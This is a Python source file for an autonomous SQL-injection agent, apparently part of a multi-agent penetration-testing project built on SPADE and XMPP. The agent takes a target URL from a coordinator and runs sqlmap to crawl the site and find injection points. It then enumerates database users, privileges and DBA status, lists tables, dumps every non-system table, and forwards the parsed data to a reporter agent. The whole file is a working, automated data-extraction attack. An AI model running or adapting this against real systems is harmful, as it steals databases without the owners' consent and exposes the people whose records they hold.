#!/usr/bin/python3.8

import argparse
import spade
import time
import random
import asyncio
import json
import csv
import io
import os
import re
import glob
from spade.agent import Agent
from spade.behaviour import FSMBehaviour, State
from spade.message import Message
from spade.template import Template

from aioxmpp import JID

CRED = '\33[31m'
CEND = '\33[0m'

newline = "\n\n"

class SQLinjector(Agent):
    def __init__(self, jid, pwd):
        super().__init__(jid, pwd)

        self.role = "SQLinjector"
        self.dumped_data = None
        self.target = None

        self.recived_msg: Message
        self.sender: str
        self.message_to_send: str

        self.count_end_messages = 0

        self.contacts = ["sqlinjector@localhost"]


    def log(self, message):
        print(f"{CRED} {self.role} {CEND}: {message}")


    class Behaviour(FSMBehaviour):
        async def on_start(self):
            pass
        async def on_end(self):
            pass


    class AwaitMsg(State):
        async def run(self):

            msg = None
            msg = await self.receive()

            if msg:

                self.agent.recived_msg = msg
                temp = JID.fromstr(str(msg.sender))
                self.agent.sender = temp.localpart + "@" + temp.domain

                self.set_next_state("InterpretMsg")
                return

            else:
                self.set_next_state("AwaitMsg")

            if self.agent.target == None:
                self.agent.message_to_send = "give target"
                self.set_next_state("SendMsg")


    class SendMsg(State):
        async def run(self):

            if self.agent.message_to_send == "give target":

                msg = Message(
                    to="coordinator@localhost",
                    body=f"{self.agent.message_to_send}",
                    metadata={
                        "performative":"inform",
                        "ontology":"security",
                    }
                )

                self.set_next_state("AwaitMsg")

                self.agent.log("'Give target' request sent")

                await self.send(msg)

                time.sleep(1)

                return

            elif self.agent.message_to_send == "coordinator_conf":
                msg = Message(
                    to="coordinator@localhost",
                    body="sql_conf",
                    metadata={
                        "performative":"inform",
                        "ontology":"security",
                    }
                )

                await self.send(msg)

                self.agent.message_to_send = "inform_reporter"

                self.agent.log("Confirmation to Coordinator sent")

                self.set_next_state("SendMsg")

                return


            elif self.agent.message_to_send == "inform_reporter":

                msg = Message(
                    to="reporter@localhost",
                    body=f"{self.agent.message_to_send}",
                    metadata={
                        "performative":"inform",
                        "ontology":"security",
                        "data_dump":str(self.agent.dumped_data) if self.agent.dumped_data else ""
                    }
                )

                await self.send(msg)

                self.agent.log("EXPLOIT FINISHED - reporter informed")

                self.set_next_state("AwaitMsg")

                return


    class InterpretMsg(State):

        async def run(self):

            if self.agent.sender == "coordinator@localhost":

                if self.agent.recived_msg.body == "inform_attackers" and self.agent.recived_msg.metadata["recipient"] == "sqli":

                    self.agent.log("Target data recived")

                    self.agent.target = self.agent.recived_msg.metadata["target"]

                    self.set_next_state("PerformExploit")

                    return

            elif self.agent.sender == "reporter@localhost":

                if self.agent.recived_msg.body == "reporter_conf":

                    self.agent.log("Reporter conf recived")
                    self.set_next_state("End")

                    return

                elif self.agent.recived_msg.body == "give data dump":

                    self.agent.log("Reporter agent requests data dump")

                    if self.agent.dumped_data is not None:
                        self.agent.message_to_send = "inform_reporter"
                        self.set_next_state("SendMsg")
                    else:
                        self.agent.log("No data dump yet, waiting for exploit to finish")
                        self.set_next_state("AwaitMsg")

                    return

            self.set_next_state("AwaitMsg")


    class PerformExploit(State):

        async def run(self):

            target_url = self.agent.target
            target_url = target_url.rstrip("/")

            self.agent.log(f"Starting SQL injection exploit on: {target_url}")

            data_dump = await self._run_full_exploit(target_url)

            self.agent.dumped_data = json.dumps(data_dump)

            self.agent.message_to_send = "coordinator_conf"

            self.set_next_state("SendMsg")

            return

        async def _async_exec(self, *cmd):
            """Run a command asynchronously without blocking the event loop."""
            try:
                self.agent.log(f"  Running: {' '.join(cmd)}")
                proc = await asyncio.create_subprocess_exec(
                    *cmd,
                    stdout=asyncio.subprocess.PIPE,
                    stderr=asyncio.subprocess.PIPE
                )
                stdout, stderr = await proc.communicate()
                return stdout.decode() if stdout else ""
            except Exception as e:
                self.agent.log(f"  Command failed: {e}")
                return ""

        def _parse_injection_points(self, stdout):
            """Parse sqlmap output to extract injection point details."""
            injection_points = []
            current_param = None

            if not stdout:
                return injection_points

            lines = stdout.split("\n")
            i = 0
            while i < len(lines):
                line = lines[i].strip()

                # Capture injection type blocks
                if line.startswith("Type:"):
                    inj_type = line.replace("Type:", "").strip()
                    title = ""
                    payload = ""

                    # Look ahead for Title and Payload
                    for j in range(i + 1, min(i + 5, len(lines))):
                        next_line = lines[j].strip()
                        if next_line.startswith("Title:"):
                            title = next_line.replace("Title:", "").strip()
                        elif next_line.startswith("Payload:"):
                            payload = next_line.replace("Payload:", "").strip()

                    injection_points.append({
                        "type": inj_type,
                        "title": title,
                        "payload": payload
                    })

                # Capture the parameter name
                if "Parameter:" in line:
                    current_param = line.replace("Parameter:", "").strip()

                i += 1

            return injection_points, current_param

        def _parse_users_and_privileges(self, stdout):
            """Parse sqlmap output for database users and their privileges/roles."""
            users = {}
            current_user = None

            if not stdout:
                return users

            for line in stdout.split("\n"):
                line = line.strip()

                # Match: [*] username or [*] username (administrator)
                user_match = re.match(r'^\[\*\]\s+(\S+)(?:\s+\(([^)]+)\))?\s*(?:\[\d+\])?', line)
                if user_match and "starting" not in line.lower() and "ending" not in line.lower():
                    username = user_match.group(1)
                    role_info = user_match.group(2) or ""
                    current_user = username
                    if current_user not in users:
                        users[current_user] = {
                            "role_info": role_info,
                            "privileges": [],
                            "roles": []
                        }

                # Match privilege lines
                if current_user and line.startswith("privilege:"):
                    priv = line.replace("privilege:", "").strip()
                    if priv and priv not in users[current_user]["privileges"]:
                        users[current_user]["privileges"].append(priv)

                # Match role lines
                if current_user and line.startswith("role:"):
                    role = line.replace("role:", "").strip()
                    if role and role not in users[current_user]["roles"]:
                        users[current_user]["roles"].append(role)

            return users

        def _parse_csv_dump(self, csv_dir, db_name):
            """Parse CSV files dumped by sqlmap into structured data."""
            tables_data = {}

            if not os.path.isdir(csv_dir):
                return tables_data

            for csv_file in glob.glob(os.path.join(csv_dir, "*.csv")):
                table_name = os.path.splitext(os.path.basename(csv_file))[0]

                try:
                    with open(csv_file, "r", encoding="utf-8", errors="replace") as f:
                        reader = csv.reader(f)
                        rows = list(reader)

                    if len(rows) > 0:
                        headers = rows[0]
                        data_rows = rows[1:]
                        tables_data[table_name] = {
                            "columns": headers,
                            "rows": data_rows
                        }
                        self.agent.log(f"  Parsed {table_name}: {len(headers)} columns, {len(data_rows)} rows")
                except Exception as e:
                    self.agent.log(f"  Failed to parse {csv_file}: {e}")

            return tables_data

        def _find_sqlmap_dump_dir(self, sqlmap_host, db_name):
            """Search for sqlmap's CSV output directory."""
            search_bases = [
                "/root/.sqlmap/output",
                "/root/.local/share/sqlmap/output",
                os.path.expanduser("~/.sqlmap/output"),
                os.path.expanduser("~/.local/share/sqlmap/output"),
            ]

            for base in search_bases:
                candidate = os.path.join(base, sqlmap_host, "dump", db_name)
                if os.path.isdir(candidate):
                    return candidate

            return None

        async def _run_full_exploit(self, target):
            """Run comprehensive sqlmap exploit: crawl, identify injection,
            enumerate users, privileges, databases, tables, and dump all data."""

            common_system_dbs = ["information_schema", "mysql", "performance_schema",
                                 "pg_catalog", "sys"]

            retrived_data = {
                "target": target,
                "dbms_type": "",
                "banner": "",
                "injection_points": [],
                "injectable_parameter": "",
                "db_users": {},
                "current_user": "",
                "current_db": "",
                "is_dba": "",
                "databases": {},
                "tables": {}
            }

            # ============================================================
            # PHASE 1: Crawl and identify injection + get banner + dbs
            # ============================================================
            self.agent.log("Phase 1: Crawling site, identifying injection points, enumerating databases...")
            stdout = await self._async_exec(
                "sqlmap", "-u", target, "--batch", "--crawl=2",
                "--dbs", "--banner"
            )

            dbms_type = "Unknown"
            banner = ""
            databases = []
            injectable_url = None
            current_user = ""
            current_db = ""

            if stdout:
                # Parse injection points
                injection_points, param = self._parse_injection_points(stdout)
                retrived_data["injection_points"] = injection_points
                retrived_data["injectable_parameter"] = param or ""

                for line in stdout.split("\n"):
                    line = line.strip()

                    if "back-end DBMS" in line and ":" in line and "testing" not in line.lower():
                        parts = line.split(":")
                        if len(parts) >= 2:
                            dbms_type = parts[-1].strip()

                    if line.startswith("banner:") or line.startswith("banner '"):
                        banner = line.replace("banner:", "").replace("banner", "").strip().strip("'\"")

                    if line.startswith("[*]") and "starting" not in line.lower() and "ending" not in line.lower() and "shutting" not in line.lower():
                        db_name = line.replace("[*]", "").strip()
                        if db_name and db_name not in common_system_dbs and db_name not in databases:
                            databases.append(db_name)

                    if "testing URL '" in line:
                        try:
                            injectable_url = line.split("'")[1]
                        except IndexError:
                            pass

            retrived_data["dbms_type"] = dbms_type
            retrived_data["banner"] = banner

            if not injectable_url:
                injectable_url = target

            self.agent.log(f"Phase 1 complete: DBMS={dbms_type}")
            self.agent.log(f"  Injection points found: {len(injection_points)}")
            self.agent.log(f"  Databases found: {databases}")
            if injectable_url != target:
                self.agent.log(f"  Injectable URL: {injectable_url}")

            # Extract hostname for sqlmap output directory
            host_match = re.search(r'https?://([^/]+)', injectable_url)
            sqlmap_host = host_match.group(1) if host_match else ""

            # ============================================================
            # PHASE 2: Enumerate users, privileges, roles, current user
            # ============================================================
            self.agent.log("Phase 2: Enumerating database users, privileges, and roles...")
            stdout = await self._async_exec(
                "sqlmap", "-u", injectable_url, "--batch",
                "--users", "--privileges", "--roles",
                "--current-user", "--current-db", "--is-dba"
            )

            if stdout:
                db_users = self._parse_users_and_privileges(stdout)
                retrived_data["db_users"] = db_users

                for line in stdout.split("\n"):
                    line = line.strip()
                    if line.startswith("current user:"):
                        current_user = line.replace("current user:", "").strip().strip("'\"")
                    elif line.startswith("current database"):
                        current_db = line.split(":")[-1].strip().strip("'\"")
                    elif line.startswith("current user is DBA:"):
                        retrived_data["is_dba"] = line.replace("current user is DBA:", "").strip()

                retrived_data["current_user"] = current_user
                retrived_data["current_db"] = current_db

                self.agent.log(f"  Current user: {current_user}")
                self.agent.log(f"  Current DB: {current_db}")
                self.agent.log(f"  Is DBA: {retrived_data['is_dba']}")
                self.agent.log(f"  DB users found: {list(db_users.keys())}")

            # ============================================================
            # PHASE 3: Enumerate tables for each database
            # ============================================================
            for db in databases:
                self.agent.log(f"Phase 3: Enumerating tables in '{db}'...")
                stdout = await self._async_exec(
                    "sqlmap", "-u", injectable_url, "--batch", "--tables", "-D", db
                )

                tables = []
                if stdout:
                    in_table_block = False
                    for line in stdout.split("\n"):
                        line = line.strip()
                        if line.startswith("+---"):
                            in_table_block = True
                            continue
                        if in_table_block and line.startswith("|"):
                            table_name = line.replace("|", "").strip()
                            if table_name and table_name != db:
                                tables.append(table_name)

                tables = list(set(tables))
                retrived_data["databases"][db] = tables
                self.agent.log(f"  Found tables: {tables}")

            # ============================================================
            # PHASE 4: Dump ALL data from each table
            # ============================================================
            for db in databases:
                for table in retrived_data["databases"].get(db, []):
                    self.agent.log(f"Phase 4: Dumping ALL data from '{db}'.'{table}'...")
                    stdout = await self._async_exec(
                        "sqlmap", "-u", injectable_url, "--batch",
                        "--dump", "-T", table, "-D", db
                    )

                # Parse CSV files
                self.agent.log(f"Phase 5: Parsing dumped CSV data for '{db}'...")
                csv_dir = self._find_sqlmap_dump_dir(sqlmap_host, db)

                if csv_dir:
                    self.agent.log(f"  Found CSV dir: {csv_dir}")
                    tables_data = self._parse_csv_dump(csv_dir, db)
                    for table_name, table_info in tables_data.items():
                        retrived_data["tables"][table_name] = {
                            "columns": table_info["columns"],
                            "rows": table_info["rows"]
                        }
                else:
                    self.agent.log(f"  No CSV directory found for {db}")

            self.agent.log("Exploit complete!")
            return retrived_data


    class End(State):
        async def run(self):

            if self.agent.count_end_messages < 1:
                self.agent.log("Shutting down")
                self.agent.count_end_messages += 1

            self.set_next_state("End")
            time.sleep(2)


    async def setup(self):
        self.log("Starting...")

        communication_template = Template(
            metadata={"ontology":"security"}
        )

        agent_behaviour = self.Behaviour()

        agent_behaviour.add_state(name="AwaitMsg", state=self.AwaitMsg(), initial=True)
        agent_behaviour.add_state(name="SendMsg", state=self.SendMsg())
        agent_behaviour.add_state(name="InterpretMsg", state=self.InterpretMsg())
        agent_behaviour.add_state(name="PerformExploit", state=self.PerformExploit())
        agent_behaviour.add_state(name="End", state=self.End())

        agent_behaviour.add_transition(source="PerformExploit", dest="SendMsg")
        agent_behaviour.add_transition(source="SendMsg", dest="AwaitMsg")
        agent_behaviour.add_transition(source="SendMsg", dest="SendMsg")
        agent_behaviour.add_transition(source="AwaitMsg", dest="AwaitMsg")
        agent_behaviour.add_transition(source="AwaitMsg", dest="SendMsg")
        agent_behaviour.add_transition(source="AwaitMsg", dest="InterpretMsg")
        agent_behaviour.add_transition(source="InterpretMsg", dest="PerformExploit")
        agent_behaviour.add_transition(source="InterpretMsg", dest="SendMsg")
        agent_behaviour.add_transition(source="InterpretMsg", dest="End")
        agent_behaviour.add_transition(source="InterpretMsg", dest="AwaitMsg")
        agent_behaviour.add_transition(source="End", dest="End")


        self.add_behaviour(agent_behaviour, communication_template)




if __name__ == "__main__":

    parser = argparse.ArgumentParser(description="Runs sqlinjector agent. He coordinates other exploit agents.")
    parser.add_argument("-jid", type=str, help="SQLinjector agents JID for XMPP service", default="sqlinjector@localhost")
    parser.add_argument("-pwd", type=str, help="SQLinjector agents password for XMPP service", default="injectorSecret")

    args = parser.parse_args()

    sqlinjector = SQLinjector(jid=args.jid, pwd=args.pwd)

    future = sqlinjector.start()
    future.result()

    while True:
        try:
            time.sleep(1)
        except KeyboardInterrupt:
            break


    sqlinjector.stop()
    spade.quit_spade()